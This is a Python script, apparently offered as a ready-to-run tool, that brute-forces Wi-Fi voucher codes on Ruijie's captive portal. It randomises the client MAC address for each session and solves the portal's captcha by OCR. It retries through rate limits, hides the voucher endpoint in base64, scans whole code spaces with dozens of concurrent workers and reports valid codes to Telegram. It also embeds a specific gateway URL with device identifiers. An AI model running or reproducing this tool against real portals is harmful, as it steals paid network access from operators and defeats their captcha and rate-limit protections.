#!/usr/bin/env python3
# ==============================================
#  Ruijie Voucher Scanner  —  v7.1
#  - GitHub license key system (device-locked)
#  - pro.py style banner & license boxes
#  - @ArrowDemon2006 async scan engine inside (captcha, session, balance)
#  - Telegram notifications
#  - Real-time stats (Speed, Tried, Hits)
#  - URL first → mode select → scan
# ==============================================

import requests
import threading
import time
import sys
import os
import asyncio
import aiohttp
import base64
import random
import re
import string
import json
from datetime import datetime
import hashlib
import platform
import ssl
import subprocess
import uuid
import urllib3

try:
    import cv2
    import ddddocr
    import numpy as np
    _HAS_OCR = True
except ImportError:
    _HAS_OCR = False

# ==================== SSL & WARNING BYPASS ====================
try:
    _create_unverified_https_context = ssl._create_unverified_context
except AttributeError:
    pass
else:
    ssl._create_default_https_context = _create_unverified_https_context
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# =============================================
#  COLORS -- Neon terminal palette
# =============================================
class C:
    RESET   = "\033[0m"
    BOLD    = "\033[1m"
    DIM     = "\033[2m"
    RED     = "\033[91m"
    GREEN   = "\033[92m"
    YELLOW  = "\033[93m"
    BLUE    = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN    = "\033[96m"
    WHITE   = "\033[97m"
    GRAY    = "\033[90m"
    BG_RED     = "\033[101m"
    BG_GREEN   = "\033[102m"
    BG_YELLOW  = "\033[103m"
    BG_BLUE    = "\033[104m"
    BG_MAGENTA = "\033[105m"
    BG_CYAN    = "\033[106m"

def cprint(text, color=C.WHITE, bold=False, end="\n"):
    b = C.BOLD if bold else ""
    print(f"{b}{color}{text}{C.RESET}", end=end)

def clear_screen():
    os.system("cls" if os.name == "nt" else "clear")

# =============================================
#  LICENSE CONFIG (GitHub-hosted keys)
# =============================================

# ==================== BANNER (pro.py style art) ====================
def _box_line(char, count, color=C.RED, bold=True):
    return f"{color}{char * count}{C.RESET}"

def print_banner():
    """Print the beautiful block-art banner."""
    R = C.RED; G = C.GREEN; Y = C.YELLOW; Cy = C.CYAN; M = C.MAGENTA
    B = C.BOLD; Rs = C.RESET
    H = "\u2501"  # heavy horizontal
    clear_screen()
    # top border (heavy)
    print(f"{M}{B}\u250f{H*54}\u2513{Rs}")
    print(f"{M}{B}\u2503{Rs}                                                      {M}{B}\u2503{Rs}")
    # MK block art (cyan)
    print(f"{M}{B}\u2503{Rs}  {Cy}      __  __  _  __                                 {M}{B}\u2503{Rs}")
    print(f"{M}{B}\u2503{Rs}  {Cy}     |  \\/  || |/ /                                 {M}{B}\u2503{Rs}")
    print(f"{M}{B}\u2503{Rs}  {Cy}     | |\\/| || ' /                                  {M}{B}\u2503{Rs}")
    print(f"{M}{B}\u2503{Rs}  {Cy}     | |  | || . \\                                  {M}{B}\u2503{Rs}")
    print(f"{M}{B}\u2503{Rs}  {Cy}     |_|  |_||_|\\_\\                                 {M}{B}\u2503{Rs}")
    print(f"{M}{B}\u2503{Rs}                                                      {M}{B}\u2503{Rs}")
    # mid divider (heavy + cross)
    print(f"{M}{B}\u2523{H*54}\u252b{Rs}")
    print(f"{M}{B}\u2503{Rs}  {G}{B}      \U0001F680  MK VOUCHER SCANNER - V7.1  \U0001F680              {M}{B}\u2503{Rs}")
    print(f"{M}{B}\u2503{Rs}  {Y}          \u2728 @ArrowDemon2006 Engine \u2022 50+ c/s \u2728          {M}{B}\u2503{Rs}")
    print(f"{M}{B}\u2517{H*54}\u251b{Rs}")
    print()

# ==================== LICENSE CHECK (pro.py style) ====================
# ========== CONFIGURATION ==========
TARGET_URL = "https://portal-as.ruijienetworks.com/api/auth/wifidog?stage=portal&gw_id=9cce887e2b7e&gw_sn=H1U72QB006007&gw_address=192.168.110.1&gw_port=2060&ip=192.168.110.46&mac=30:f2:3c:ef:bf:37&slot_num=8&nasip=192.168.1.38&ssid=VLAN233&ustate=0&mac_req=1&url=http%3A%2F%2F192.168.0.1%2F&chap_id=%5C140&chap_challenge=%5C037%5C061%5C072%5C122%5C040%5C141%5C252%5C331%5C122%5C375%5C042%5C015%5C130%5C263%5C365%5C222%5C"
VOUCHER_PARAM     = "voucher"
SUCCESS_KEYWORD   = "success"
THREADS           = 50
START_CODE        = 0
END_CODE          = 999999
TELEGRAM_BOT_TOKEN = "YOUR_BOT_TOKEN"
TELEGRAM_CHAT_ID   = "YOUR_CHAT_ID"
FOUND_FILE         = "found_voucher.txt"
RESULT_FILE        = os.path.expanduser("~/scan_results.txt")
RESUME_FILE        = "voucher_resume.json"
# ===================================

# @ArrowDemon2006 engine globals
_connector   = None
_voucher_sem = None
_ocr         = None
stop_flag    = False
found_codes  = []
limited_codes = []
retry_total  = 0

# Original globals (keep for stats display)
tried     = 0
hits      = []
lock      = threading.Lock()
start_time = None


# =============================================
#  TELEGRAM
# =============================================
def send_telegram(message):
    """Send message to Telegram"""
    if TELEGRAM_BOT_TOKEN == "YOUR_BOT_TOKEN":
        return
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    try:
        requests.post(url, json={"chat_id": TELEGRAM_CHAT_ID, "text": message}, timeout=3)
    except:
        pass


# =============================================
#  @ArrowDemon2006 ENGINE — Network helpers
# =============================================
def get_mac():
    """Generate a random MAC address."""
    b = random.choice([0x02, 0x06, 0x0A, 0x0E])
    return ":".join(f"{x:02x}" for x in ([b] + [random.randint(0, 255) for _ in range(5)]))

def replace_mac(url, new_mac):
    """Replace the mac= parameter in a URL."""
    return re.sub(r'(?<=mac=)[^&]+', new_mac, url)

async def get_session_id(sess, session_url, previous=None):
    """Get session ID by visiting portal URL (mac is randomized)."""
    url = replace_mac(session_url, get_mac())
    headers = {
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'user-agent': 'Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 '
                      '(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        'upgrade-insecure-requests': '1',
    }
    try:
        async with sess.get(url, headers=headers, allow_redirects=True, ssl=False) as r:
            sid = re.search(r"[?&]sessionId=([a-zA-Z0-9]+)", str(r.url))
            return sid.group(1) if sid else previous
    except:
        return previous


# =============================================
#  @ArrowDemon2006 ENGINE — Captcha (ddddocr + OpenCV)
# =============================================
def _init_ocr():
    global _ocr
    if _ocr is None and _HAS_OCR:
        try:
            _ocr = ddddocr.DdddOcr(show_ad=False)
        except:
            _ocr = None
    return _ocr

def _ocr_sync(image_bytes):
    ocr = _init_ocr()
    if ocr is None:
        return None
    nparr = np.frombuffer(image_bytes, np.uint8)
    img   = cv2.imdecode(nparr, cv2.IMREAD_COLOR)
    if img is None:
        return None
    gray  = cv2.cvtColor(img, cv2.COLOR_BGR2GRAY)
    blur  = cv2.GaussianBlur(gray, (3, 3), 0)
    _, th = cv2.threshold(blur, 0, 255, cv2.THRESH_BINARY + cv2.THRESH_OTSU)
    _, buf = cv2.imencode('.png', th)
    return ocr.classification(buf.tobytes()).upper()

async def Captcha_Text(img_bytes):
    return await asyncio.to_thread(_ocr_sync, img_bytes)

async def Captcha_Image(sess, session_id):
    h = {
        'authority': 'portal-as.ruijienetworks.com',
        'accept': 'image/*,*/*;q=0.8',
        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 '
                      '(KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36',
    }
    async with sess.get(
        'https://portal-as.ruijienetworks.com/api/auth/captcha/image',
        params={'sessionId': session_id, '_t': str(time.time())},
        headers=h, ssl=False
    ) as r:
        return await r.read()

async def Varify_Captcha(sess, session_id, text):
    h = {
        'authority': 'portal-as.ruijienetworks.com',
        'content-type': 'application/json',
        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 '
                      '(KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36',
    }
    async with sess.post(
        'https://portal-as.ruijienetworks.com/api/auth/captcha/verify',
        headers=h, json={'sessionId': session_id, 'authCode': text}, ssl=False
    ) as r:
        d = await r.json()
        return session_id if d.get("success") is True else None


# =============================================
#  @ArrowDemon2006 ENGINE — Balance / time check
# =============================================
async def Code_Expires_Date(session_id):
    h_macc2 = {
        'authority': 'portal-as.ruijienetworks.com',
        'accept': 'application/json, */*; q=0.01',
        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 '
                      '(KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36',
    }
    h_auth = {
        'authority': 'portal-as.ruijienetworks.com',
        'accept': 'application/json, text/javascript, */*; q=0.01',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/json;',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                      '(KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 Edg/148.0.0.0',
        'x-requested-with': 'XMLHttpRequest',
    }
    endpoints = [
        (f'https://portal-as.ruijienetworks.com/api/auth/balance/getBalance/{session_id}', h_auth),
        (f'https://portal-as.ruijienetworks.com/api/macc2/balance/getBalance/{session_id}', h_macc2),
    ]
    for url, headers in endpoints:
        try:
            async with aiohttp.ClientSession(
                connector=_connector, connector_owner=False,
                cookie_jar=aiohttp.CookieJar(),
                timeout=aiohttp.ClientTimeout(total=15)
            ) as s:
                async with s.get(url, headers=headers, ssl=False) as r:
                    data = await r.json()
                    res  = data.get('result', {})
                    plan = res.get('profileName', 'Unknown')
                    remaining = res.get('remainingMinutes')
                    if remaining is not None:
                        remaining = int(remaining)
                        if remaining >= 0:
                            hh, mm = divmod(remaining, 60)
                            time_str = f"{hh}h {mm}m" if hh else f"{mm}m"
                        else:
                            time_str = f"Expired ({remaining} mins)"
                        return f"Plan: {plan} | Time: {time_str}"
                    total = res.get('totalMinutes')
                    if total is not None:
                        hh, mm = divmod(int(total), 60)
                        time_str = f"{hh}h {mm}m" if hh else f"{mm}m"
                        return f"Plan: {plan} | Time: {time_str}"
        except:
            continue
    return "Plan:Unknown | Time:Unknown"


# =============================================
#  @ArrowDemon2006 ENGINE — Voucher POST endpoint
# =============================================
_post_url = base64.b64decode(
    b'aHR0cHM6Ly9wb3J0YWwtYXMucnVpamllbmV0d29ya3MuY29tL2FwaS9hdXRoL3ZvdWNoZXIvP2xhbmc9ZW5fVVM='
).decode()


# =============================================
#  @ArrowDemon2006 ENGINE — Core voucher check
# =============================================
async def perform_check(session_url, code):
    """Real voucher check: session → captcha → verify → POST → detect result."""
    global retry_total, tried, hits

    for attempt in range(3):
        async with aiohttp.ClientSession(
            connector=_connector, connector_owner=False,
            cookie_jar=aiohttp.CookieJar(),
            timeout=aiohttp.ClientTimeout(total=30)
        ) as sess:
            session_id = await get_session_id(sess, session_url)
            if not session_id:
                return

            # Solve captcha
            auth_code = None
            if _HAS_OCR:
                for _ in range(8):
                    try:
                        img      = await Captcha_Image(sess, session_id)
                        text     = await Captcha_Text(img)
                        if not text:
                            continue
                        verified = await Varify_Captcha(sess, session_id, text)
                        if verified:
                            auth_code = text
                            break
                    except:
                        pass

            if not auth_code:
                if not _HAS_OCR:
                    auth_code = ""
                else:
                    return

            if stop_flag:
                return

            payload = {
                "accessCode": code,
                "sessionId":  session_id,
                "apiVersion": 1,
                "authCode":   auth_code,
            }
            headers = {
                "authority":       "portal-as.ruijienetworks.com",
                "accept":          "*/*",
                "content-type":    "application/json",
                "origin":          "https://portal-as.ruijienetworks.com",
                "user-agent":      "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 "
                                   "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
            }
            try:
                async with sess.post(_post_url, json=payload, headers=headers, ssl=False) as r:
                    response = await r.text()
            except:
                return

        if 'request limited' in response:
            retry_total += 1
            await asyncio.sleep(0.5)
            continue
        break
    else:
        return

    # Count as tried
    with lock:
        tried += 1

    # Detect result
    if 'logonUrl' in response:
        info = await Code_Expires_Date(session_id)
        found_codes.append(f"{code} | {info}")
        with lock:
            hits.append(code)
        try:
            with open(RESULT_FILE, "a", encoding="utf-8") as f:
                f.write(f"[SUCCESS] {code}  |  {info}\n")
        except:
            pass
        send_telegram(f"✅ Voucher found: {code}\n{info}\nURL: {session_url}")
        print(f"\n[+] SUCCESS CODE: {code} | {info}")

    elif 'STA' in response:
        info = await Code_Expires_Date(session_id)
        limited_codes.append(f"{code} | {info}")
        try:
            with open(RESULT_FILE, "a", encoding="utf-8") as f:
                f.write(f"[LIMITED] {code}  |  {info}\n")
        except:
            pass
        send_telegram(f"⚠️ LIMITED CODE: {code}\n{info}")
        print(f"\n[-] LIMITED CODE: {code} | {info}")


# =============================================
#  CODE ITERATOR — number range
# =============================================
def iter_range_codes(start, end):
    """Yield codes from start to end (zero-padded to max digit length)."""
    digits = max(len(str(start)), len(str(end)))
    codes = [str(i).zfill(digits) for i in range(start, end + 1)]
    random.shuffle(codes)
    for c in codes:
        yield c

def iter_random_codes(length, count=None):
    """Yield random digit codes of given length."""
    i = 0
    while count is None or i < count:
        yield "".join(random.choice(string.digits) for _ in range(length))
        i += 1

def iter_letter_codes(length, count=None):
    """Yield random lowercase-letter codes of given length."""
    i = 0
    while count is None or i < count:
        yield "".join(random.choice(string.ascii_lowercase) for _ in range(length))
        i += 1

def iter_mixed_codes(length, count=None):
    """Yield random alphanumeric (lowercase + digit) codes of given length."""
    pool = string.ascii_lowercase + string.digits
    i = 0
    while count is None or i < count:
        yield "".join(random.choice(pool) for _ in range(length))
        i += 1


# =============================================
#  STATS PRINTER (original style — don't change)
# =============================================
def stats_printer():
    """Print real-time stats"""
    while not stop_flag:
        time.sleep(1)
        elapsed = time.time() - start_time
        speed = tried / elapsed if elapsed > 0 else 0
        sys.stdout.write(f"\r\U0001F552 SPEED: {speed:.1f} c/s | TRIED: {tried} | HITS: {len(hits)} | CURRENT: {tried:06d}")
        sys.stdout.flush()
    print()  # newline


# =============================================
#  ASYNC SCAN RUNNER
# =============================================
async def run_scan(session_url, start_code, end_code, workers, code_list=None):
    """Run the async scan — @ArrowDemon2006 engine inside."""
    global _voucher_sem, stop_flag, _connector, tried, hits
    global found_codes, limited_codes, retry_total

    _init_ocr()

    tried          = 0
    hits           = []
    found_codes    = []
    limited_codes  = []
    retry_total    = 0
    stop_flag      = False

    _connector   = aiohttp.TCPConnector(limit=workers + 100, ssl=False)
    _voucher_sem = asyncio.Semaphore(workers)

    # Build code source
    if code_list:
        all_codes = code_list
        total = len(all_codes)
        code_iter = iter(all_codes)
    else:
        digits = max(len(str(start_code)), len(str(end_code)))
        total = end_code - start_code + 1
        code_iter = iter_range_codes(start_code, end_code)

    # Display scan header
    cprint(f"\n  [+] Mode: Digit-only ({digits}-digit)", C.CYAN, bold=True)
    cprint(f"  [+] Range: {str(start_code).zfill(digits)} -> {str(end_code).zfill(digits)} ({total:,} codes)", C.YELLOW)
    cprint(f"  [+] Workers: {workers}\n", C.GREEN)

    # Start stats printer thread
    global start_time
    start_time = time.time()
    stats_thread = threading.Thread(target=stats_printer, daemon=True)
    stats_thread.start()

    checked = 0
    try:
        while not stop_flag:
            batch = []
            for _ in range(500):
                try:
                    batch.append(next(code_iter))
                except StopIteration:
                    break
            if not batch:
                break

            async def _check(c):
                async with _voucher_sem:
                    await perform_check(session_url, c)

            await asyncio.gather(*[_check(c) for c in batch], return_exceptions=True)
            checked += len(batch)

    except (asyncio.CancelledError, KeyboardInterrupt):
        stop_flag = True
    finally:
        try:
            await _connector.close()
        except:
            pass

    # Final report
    elapsed = time.time() - start_time
    cprint(f"\n  [+] Completed in {elapsed:.2f} seconds", C.GREEN, bold=True)
    cprint(f"      Checked: {checked} | Found: {len(found_codes)} | Limited: {len(limited_codes)} | Retries: {retry_total}", C.CYAN)
    if hits:
        cprint(f"  [+] Voucher found: {hits[0]}", C.GREEN, bold=True)
        with open(FOUND_FILE, "w") as f:
            f.write(f"{hits[0]}\n")
        if found_codes:
            cprint("  [+] All success codes:", C.YELLOW)
            for c in found_codes:
                cprint(f"      {c}", C.GREEN)
    else:
        cprint("  [-] No valid voucher found in range.", C.RED)
        send_telegram(f"Brute-force finished on {session_url}\nTried {tried} codes, no hits.")


# =============================================
#  MAIN — URL first → ask range → scan
# =============================================
def select_mode():
    """Beautiful colored mode selection -- digit / letter / mixed separated."""
    clear_screen()
    print_banner()

    # Title
    cprint("  \u2554\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2557", C.MAGENTA, bold=True)
    cprint("  \u2551          \u2728 SELECT SCAN MODE \u2728              \u2551", C.MAGENTA, bold=True)
    cprint("  \u255A\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u255D", C.MAGENTA, bold=True)
    print()

    # -- Digit-only modes --
    cprint("  \u250C\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2510", C.CYAN, bold=True)
    cprint("  │  🔢  DIGIT ONLY  (ဂဏန်းသီးသန့်)          │", C.CYAN, bold=True)
    cprint("  └────────────────────────────────────────────┘", C.CYAN, bold=True)
    cprint("     ❶  6-digit      000000 ➞ 999999       ", C.YELLOW)
    cprint("     ❷  7-digit      0000000 ➞ 9999999     ", C.YELLOW)
    cprint("     ❸  8-digit      00000000 ➞ 99999999   ", C.YELLOW)
    cprint("     ❹  9-digit      000000000 ➞ 999999999 ", C.YELLOW)
    cprint("     ❺  Custom range (enter start & end)   ", C.YELLOW)
    print()

    # -- Letter-only modes --
    cprint("  ┌────────────────────────────────────────────┐", C.GREEN, bold=True)
    cprint("  │  🔤  LETTER ONLY  (အက္ခရာသီးသန့်)        │", C.GREEN, bold=True)
    cprint("  └────────────────────────────────────────────┘", C.GREEN, bold=True)
    cprint("     ❻  6-letter     aaaaaa ➞ zzzzzz       ", C.GREEN)
    cprint("     ❼  7-letter     aaaaaaa ➞ zzzzzzz     ", C.GREEN)
    cprint("     ❽  8-letter     aaaaaaaa ➞ zzzzzzzz   ", C.GREEN)
    print()

    # -- Mixed modes --
    cprint("  ┌────────────────────────────────────────────┐", C.MAGENTA, bold=True)
    cprint("  │  🔀  MIXED  (ဂဏန်း+အက္ခရာ)          │", C.MAGENTA, bold=True)
    cprint("  └────────────────────────────────────────────┘", C.MAGENTA, bold=True)
    cprint("     ❾  6-mixed      a-z + 0-9  (6 chars)  ", C.MAGENTA)
    cprint("     ❿  7-mixed      a-z + 0-9  (7 chars)  ", C.MAGENTA)
    cprint("     ⓫  8-mixed      a-z + 0-9  (8 chars)  ", C.MAGENTA)
    print()

    cprint("  ╔════════════════════════════════════════════╗", C.GRAY)
    choice = input(f"  {C.CYAN}{C.BOLD}[💬] Select mode (1-11): {C.RESET}").strip()
    return choice


def main():
    global stop_flag

    clear_screen()
    print_banner()

    # ── Password Protection ──
    ACCESS_PASSWORD = "1272006"
    cprint("  ┌────────────────────────────────────────────┐", C.MAGENTA, bold=True)
    cprint("  │            ENTER ACCESS PASSWORD           │", C.MAGENTA, bold=True)
    cprint("  └────────────────────────────────────────────┘", C.MAGENTA, bold=True)
    user_pass = input(f"  {C.CYAN}[💬] Password: {C.RESET}").strip()

    if user_pass != ACCESS_PASSWORD:
        cprint("\n  [!] Incorrect Password! Access Denied.", C.RED, bold=True)
        sys.exit(0)
    
    cprint("  [+] Access Granted! Welcome.", C.GREEN, bold=True)
    time.sleep(1)
    clear_screen()
    print_banner()

    # ── Step 1: Ask for URL ──
    cprint("  ── TARGET URL ──────────────────────────────", C.BLUE, bold=True)
    cprint(f"  Default: {TARGET_URL[:60]}...", C.GRAY)
    use_default = input(f"  {C.CYAN}[?] Use default URL? (y/n): {C.RESET}").strip().lower()
    if use_default == "y" or use_default == "":
        session_url = TARGET_URL
    else:
        session_url = input(f"  {C.CYAN}[?] Enter Session URL: {C.RESET}").strip()
        if not session_url:
            cprint("  [-] No URL provided. Using default.", C.RED)
            session_url = TARGET_URL
    cprint(f"  [+] Target set.", C.GREEN)
    print()

    # ── Step 2: Mode selection (beautiful colored) ──
    choice = select_mode()

    # Parse choice into mode config
    # mode_type: "digit" | "letter" | "mixed" | "custom"
    # For digit: start_code, end_code (sequential)
    # For letter/mixed: length (random infinite)
    mode_type = None
    length = None
    start_code = 0
    end_code = 0

    if choice == "1":
        mode_type = "digit"; start_code = 0; end_code = 999999
    elif choice == "2":
        mode_type = "digit"; start_code = 0; end_code = 9999999
    elif choice == "3":
        mode_type = "digit"; start_code = 0; end_code = 99999999
    elif choice == "4":
        mode_type = "digit"; start_code = 0; end_code = 999999999
    elif choice == "5":
        mode_type = "custom"
        try:
            start_code = int(input(f"  {C.CYAN}[?] Start code (e.g. 0): {C.RESET}").strip())
            end_code   = int(input(f"  {C.CYAN}[?] End code   (e.g. 999999): {C.RESET}").strip())
        except ValueError:
            cprint("  [-] Invalid number. Using 6-digit default.", C.RED)
            mode_type = "digit"; start_code = 0; end_code = 999999
    elif choice == "6":
        mode_type = "letter"; length = 6
    elif choice == "7":
        mode_type = "letter"; length = 7
    elif choice == "8":
        mode_type = "letter"; length = 8
    elif choice == "9":
        mode_type = "mixed"; length = 6
    elif choice == "10":
        mode_type = "mixed"; length = 7
    elif choice == "11":
        mode_type = "mixed"; length = 8
    else:
        cprint("  [-] Invalid choice. Using 6-digit default.", C.RED)
        mode_type = "digit"; start_code = 0; end_code = 999999

    print()

    # ── Step 3: Workers ──
    cprint("  ── CONFIGURATION ───────────────────────────", C.BLUE, bold=True)
    workers_inp = input(f"  {C.CYAN}[?] Workers (default {THREADS}): {C.RESET}").strip()
    try:
        workers = int(workers_inp) if workers_inp else THREADS
    except ValueError:
        workers = THREADS

    # ── Display summary ──
    print()
    cprint("  +===========================================+", C.MAGENTA, bold=True)
    cprint("  |              SCAN SUMMARY                 |", C.MAGENTA, bold=True)
    cprint("  +===========================================+", C.MAGENTA, bold=True)

    if mode_type in ("digit", "custom"):
        digits = max(len(str(start_code)), len(str(end_code)))
        cprint(f"  |  Mode:   {C.YELLOW}Digit-only{C.MAGENTA} ({digits}-digit)            |", C.MAGENTA)
        cprint(f"  |  Range:  {C.YELLOW}{str(start_code).zfill(digits)} → {str(end_code).zfill(digits)}{C.MAGENTA}          |", C.MAGENTA)
    elif mode_type == "letter":
        cprint(f"  |  Mode:   {C.GREEN}Letter-only{C.MAGENTA} ({length}-char)             |", C.MAGENTA)
        cprint(f"  |  Type:   {C.GREEN}a-z lowercase (random infinite){C.MAGENTA}  |", C.MAGENTA)
    elif mode_type == "mixed":
        cprint(f"  |  Mode:   {C.MAGENTA}Mixed{C.MAGENTA} ({length}-char)                   |", C.MAGENTA)
        cprint(f"  |  Type:   {C.MAGENTA}a-z + 0-9 (random infinite){C.MAGENTA}      |", C.MAGENTA)

    cprint(f"  |  Workers:{C.CYAN} {workers}{C.MAGENTA}                            |", C.MAGENTA)
    if _HAS_OCR:
        cprint(f"  |  Captcha:{C.GREEN} ddddocr ✓{C.MAGENTA}                        |", C.MAGENTA)
    else:
        cprint(f"  |  Captcha:{C.RED} NOT installed{C.MAGENTA}                  |", C.MAGENTA)
    cprint("  +===========================================+", C.MAGENTA, bold=True)
    print()

    # ── Confirm ──
    cprint("  [!] Use only on authorized networks!", C.RED, bold=True)
    confirm = input(f"  {C.YELLOW}{C.BOLD}[?] Type 'yes' to start: {C.RESET}").strip().lower()
    if confirm != "yes":
        cprint("  [-] Aborted.", C.RED)
        sys.exit(0)

    # ── Run scan ──
    if mode_type in ("letter", "mixed"):
        asyncio.run(_run_random_scan(session_url, length, workers, mode_type))
    else:
        asyncio.run(run_scan(session_url, start_code, end_code, workers))


async def _run_random_scan(session_url, length, workers, mode_type="digit"):
    """Random infinite scan mode — supports digit / letter / mixed."""
    global _voucher_sem, stop_flag, _connector, tried, hits
    global found_codes, limited_codes, retry_total

    _init_ocr()

    tried          = 0
    hits           = []
    found_codes    = []
    limited_codes  = []
    retry_total    = 0
    stop_flag      = False

    _connector   = aiohttp.TCPConnector(limit=workers + 100, ssl=False)
    _voucher_sem = asyncio.Semaphore(workers)

    # Choose iterator based on mode_type
    if mode_type == "letter":
        code_iter = iter_letter_codes(length)
        mode_label = f"Letter-only ({length}-char a-z)"
    elif mode_type == "mixed":
        code_iter = iter_mixed_codes(length)
        mode_label = f"Mixed ({length}-char a-z+0-9)"
    else:
        code_iter = iter_random_codes(length)
        mode_label = f"Digit-only ({length}-digit)"

    cprint(f"\n  [+] Mode: {mode_label}", C.CYAN, bold=True)
    cprint(f"  [+] Workers: {workers} | Infinite random scan\n", C.YELLOW)

    global start_time
    start_time = time.time()
    stats_thread = threading.Thread(target=stats_printer, daemon=True)
    stats_thread.start()

    checked = 0
    try:
        while not stop_flag:
            batch = []
            for _ in range(500):
                try:
                    batch.append(next(code_iter))
                except StopIteration:
                    break
            if not batch:
                break

            async def _check(c):
                async with _voucher_sem:
                    await perform_check(session_url, c)

            await asyncio.gather(*[_check(c) for c in batch], return_exceptions=True)
            checked += len(batch)

    except (asyncio.CancelledError, KeyboardInterrupt):
        stop_flag = True
    finally:
        try:
            await _connector.close()
        except:
            pass

    elapsed = time.time() - start_time
    cprint(f"\n  [+] Completed in {elapsed:.2f} seconds", C.GREEN, bold=True)
    cprint(f"      Checked: {checked} | Found: {len(found_codes)} | Limited: {len(limited_codes)} | Retries: {retry_total}", C.CYAN)
    if hits:
        cprint(f"  [+] Voucher found: {hits[0]}", C.GREEN, bold=True)
        with open(FOUND_FILE, "w") as f:
            f.write(f"{hits[0]}\n")
    else:
        cprint("  [-] No valid voucher found.", C.RED)
        send_telegram(f"Scan finished\nTried {tried} codes, no hits.")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        cprint("\n  [!] Interrupted by user.", C.YELLOW)
        sys.exit(0)
